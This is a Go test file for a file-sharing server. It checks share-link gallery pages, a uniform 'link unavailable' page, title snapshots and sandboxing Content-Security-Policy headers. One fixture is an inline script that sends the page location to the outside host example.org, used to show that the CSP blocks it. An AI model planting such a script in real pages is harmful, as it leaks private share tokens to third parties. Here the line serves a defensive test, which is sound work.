package server

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"artitail/internal/store"
)

// A link to several photos opens a page of all of them (the share dialog says この版の画像 N 枚), in the viewer's
// order, with nothing else of the version and no script. One photo, or a page, still opens the file itself.
func TestShareGallery(t *testing.T) {
	_, app, sh := newShareApp(t)
	body, ct := multipartBody(t, map[string]string{"title": "<b>旅行</b>"},
		map[string]string{"image.png": "x", "image-2.png": "x", "image-10.png": "x", "notes.txt": "x"})
	var out struct{ Artifact store.Meta }
	json.Unmarshal(post(app, body, ct).Body.Bytes(), &out)
	tok := makeShare(t, app, out.Artifact.ID, `{"days":1}`).Token
	p := "/s/" + tok + "/"
	for _, root := range []string{p, "/s/" + tok} { // srcs are absolute: the root without its slash works too
		rec := do(sh, "GET", root, "")
		page := rec.Body.String()
		at := func(s string) int { return strings.Index(page, `src="`+p+s+`"`) }
		if rec.Code != 200 || rec.Header().Get("Content-Type") != "text/html; charset=utf-8" ||
			rec.Header().Get("Content-Security-Policy") != "sandbox; default-src 'none'; style-src 'unsafe-inline'; img-src "+shareBase {
			t.Fatalf("%s: %d %v", root, rec.Code, rec.Header())
		}
		if !(at("image.png") >= 0 && at("image.png") < at("image-2.png") && at("image-2.png") < at("image-10.png")) ||
			strings.Contains(page, "notes.txt") || strings.Contains(page, "<script") || strings.Contains(page, "<b>") ||
			!strings.Contains(page, "<h1>&lt;b&gt;旅行&lt;/b&gt;</h1>") {
			t.Errorf("%s:\n%s", root, page)
		}
	}
	for _, f := range []string{"image.png", "image-2.png", "image-10.png"} {
		if rec := do(sh, "GET", p+f, ""); rec.Code != 200 {
			t.Errorf("%s: %d", f, rec.Code)
		}
	}
	for _, files := range []map[string]string{{"one.png": "x", "notes.txt": "x"}, {"index.html": "x", "a.png": "x", "b.png": "x"}} {
		m := publish(t, app, "", files)
		q := "/s/" + makeShare(t, app, m.ID, `{"days":1}`).Token + "/"
		if rec := do(sh, "GET", q, ""); rec.Code != 302 || rec.Header().Get("Location") != q+m.Entry {
			t.Errorf("%v: %d %s", files, rec.Code, rec.Header().Get("Location"))
		}
	}
}

// A link that shows nothing (unknown or revoked, expired, its artifact deleted) answers one small page for a
// phone, the same words for all, so it doesn't tell whether a token was made; with every share header.
func TestShareLinkGonePage(t *testing.T) {
	a, app, sh := newShareApp(t)
	m := publish(t, app, "", map[string]string{"index.html": "x"})
	expired := makeShare(t, app, m.ID, `{"days":1}`).Token
	a.Shares.list[len(a.Shares.list)-1].Expires = time.Now().Add(-time.Second)
	other := publish(t, app, "", map[string]string{"index.html": "x"})
	deleted := makeShare(t, app, other.ID, `{"days":1}`).Token
	a.Store.InArtifact(other.ID, 1, func() { // the record stays (as if dropping it had failed): only the artifact is gone
		os.RemoveAll(filepath.Join(a.Store.Dir(), other.ID))
	})
	var first string
	for p, code := range map[string]int{"/s/AAAAAAAAAAAAAAAAAAAAAA/": 404, "/s/" + expired + "/index.html": 410, "/s/" + deleted + "/": 404, "/": 404} {
		rec := do(sh, "GET", p, "")
		h, body := rec.Header(), rec.Body.String()
		if rec.Code != code || h.Get("Content-Type") != "text/html; charset=utf-8" || !strings.HasPrefix(h.Get("Content-Security-Policy"), "sandbox;") ||
			h.Get("X-Robots-Tag") == "" || h.Get("Referrer-Policy") != "no-referrer" || h.Get("Cache-Control") != "no-store" {
			t.Errorf("%s: %d %v", p, rec.Code, h)
		}
		if !strings.Contains(body, "このリンクは使えません") || !strings.Contains(body, "This link is no longer available") || !strings.Contains(body, `name="viewport"`) {
			t.Errorf("%s: %s", p, body)
		}
		if first == "" {
			first = body
		} else if body != first {
			t.Errorf("%s: another page", p)
		}
	}
}

// A link's page has the title the artifact had when the link was made: one edited later stays in the tailnet.
// A link from before titles were kept has the entry's name.
func TestShareLinkKeepsItsTitle(t *testing.T) {
	a, app, sh := newShareApp(t)
	body, ct := multipartBody(t, map[string]string{"title": "旅行"}, map[string]string{"image.png": "x", "image-2.png": "x"})
	var out struct{ Artifact store.Meta }
	json.Unmarshal(post(app, body, ct).Body.Bytes(), &out)
	id := out.Artifact.ID
	tok := makeShare(t, app, id, `{"days":1}`).Token
	if rec := do(app, "PATCH", "/api/artifacts/"+id, `{"title":"社外秘"}`, page...); rec.Code != 200 {
		t.Fatalf("edit: %d %s", rec.Code, rec.Body)
	}
	if p := do(sh, "GET", "/s/"+tok+"/", "").Body.String(); !strings.Contains(p, "<h1>旅行</h1>") || !strings.Contains(p, `<html lang="ja">`) || strings.Contains(p, "社外秘") {
		t.Errorf("the link's page:\n%s", p)
	}
	old, err := a.Shares.Add(Share{ID: id, Version: 1, Created: time.Now()})
	if err != nil {
		t.Fatal(err)
	}
	if p := do(sh, "GET", "/s/"+old.Token+"/", "").Body.String(); !strings.Contains(p, "<h1>image.png</h1>") || !strings.Contains(p, `<html lang="en">`) || strings.Contains(p, "社外秘") {
		t.Errorf("an older link's page:\n%s", p)
	}
}

// A shared page's script may read its own files, and sends nothing to other sites (its link, say).
func TestSharedPageConnectsOnlyHome(t *testing.T) {
	a, app, sh := newShareApp(t)
	m := publish(t, app, "", map[string]string{"index.html": "<script>fetch('https://example.org/?'+location)</script>"})
	tok := makeShare(t, app, m.ID, `{"days":1}`).Token
	// Every fetch directive falls back to default-src; none is set apart, and nothing but the share origin
	// (and the page's own inline, data: and blob: content) is allowed. A browser check is in the commit message.
	csp := do(sh, "GET", "/s/"+tok+"/index.html", "").Header().Get("Content-Security-Policy")
	want := "; default-src " + shareBase + " 'unsafe-inline' 'unsafe-eval' data: blob:; form-action " + shareBase
	if !strings.HasPrefix(csp, "sandbox allow-scripts") || !strings.HasSuffix(csp, want) || strings.Count(csp, "-src") != 1 || strings.Contains(csp, "*") {
		t.Errorf("shared: %q", csp)
	}
	// In the tailnet its pages may fetch what they like over TLS, but not http: (a server on localhost)
	want = "; default-src " + a.FilesURL + " https: wss: 'unsafe-inline' 'unsafe-eval' data: blob:; form-action " + a.FilesURL + " https:"
	if csp := do(a.FilesHandler(), "GET", "/"+m.ID+"/v1/index.html", "").Header().Get("Content-Security-Policy"); !strings.HasPrefix(csp, "sandbox allow-scripts") || !strings.HasSuffix(csp, want) || strings.Contains(strings.ReplaceAll(csp, a.FilesURL, ""), "http:") || strings.Contains(csp, "*") {
		t.Errorf("in the tailnet: %q", csp)
	}
}
